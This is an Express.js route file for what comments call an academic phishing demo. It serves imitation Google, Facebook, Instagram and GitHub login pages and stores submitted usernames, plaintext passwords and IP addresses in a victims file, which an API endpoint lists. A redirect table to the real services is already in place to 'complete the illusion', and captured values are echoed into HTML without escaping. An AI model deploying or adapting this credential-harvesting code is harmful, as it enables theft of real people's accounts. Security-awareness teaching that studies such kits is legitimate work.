const express = require('express');
const router = express.Router();
const path = require('path');
const fs = require('fs-extra');
const Victim = require('../models/Victim'); // Keeping for reference, but using file storage

// --- Serve Simulation Pages ---
router.get('/google-secure-login', (req, res) => {
    res.sendFile(path.join(__dirname, '../templates/google-login.html'));
});

router.get('/facebook-verify-account', (req, res) => {
    res.sendFile(path.join(__dirname, '../templates/facebook-login.html'));
});

router.get('/instagram-login', (req, res) => {
    res.sendFile(path.join(__dirname, '../templates/instagram-login.html'));
});

router.get('/github-login', (req, res) => {
    res.sendFile(path.join(__dirname, '../templates/github-login.html'));
});

// --- Capture Credentials (POST from Fake Forms) ---
router.post('/capture', async (req, res) => {
    const { service, username, password } = req.body;

    // Save to Local JSON File (More robust for demos than MongoDB)
    const filePath = path.join(__dirname, '../victims.json');

    try {
        console.log(`[attempting Capture] ${service} - ${username}`);

        let victims = [];
        // Check if file exists and read it
        if (await fs.pathExists(filePath)) {
            victims = await fs.readJson(filePath);
        }

        const newVictim = {
            _id: Date.now().toString(), // Fake ID
            service,
            username,
            password,
            ip: req.ip || '127.0.0.1',
            timestamp: new Date()
        };

        victims.push(newVictim);
        await fs.writeJson(filePath, victims, { spaces: 2 });

        console.log(`[CAPTURED SUCCESS] ${service} credentials for ${username} saved to file.`);
    } catch (err) {
        console.error("Error saving victim to file:", err);
    }

    // Redirect to the ACTUAL service to complete the illusion (or a "You got phished" page)
    const realLinks = {
        'Google': 'https://accounts.google.com',
        'Facebook': 'https://www.facebook.com',
        'Instagram': 'https://www.instagram.com',
        'GitHub': 'https://github.com/login'
    };

    // For academic demo, we'll show a "You got phished" page instead of redirecting
    res.send(`
        <body style="background:#1a1a1a; color:white; font-family:sans-serif; text-align:center; padding:50px;">
            <h1 style="color:#ff4444; font-size:40px;">🎣 PHISHING SUCCESSFUL!</h1>
            <p style="font-size:20px;">You just entered your credentials into a fake page.</p>
            <div style="background:#333; padding:20px; border-radius:10px; display:inline-block; margin-top:20px; text-align:left;">
                <p><strong>Service:</strong> ${service}</p>
                <p><strong>Username:</strong> ${username}</p>
                <p><strong>Password:</strong> ${password}</p>
                <p><strong>IP Address:</strong> ${req.ip}</p>
            </div>
            <p style="margin-top:30px;">Check the <strong>"Victim Data"</strong> tab in the main app to see this entry.</p>
            <button onclick="window.close()" style="padding:10px 20px; cursor:pointer;">Close Window</button>
        </body>
    `);
});

// --- API to Get Captured Data ---
router.get('/victims', async (req, res) => {
    const filePath = path.join(__dirname, '../victims.json');
    try {
        if (await fs.pathExists(filePath)) {
            const victims = await fs.readJson(filePath);
            // Sort by timestamp desc
            victims.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            res.json(victims);
        } else {
            res.json([]);
        }
    } catch (err) {
        console.error("Error reading victim file:", err);
        res.status(500).json({ error: "Failed to fetch victim data" });
    }
});

module.exports = router;
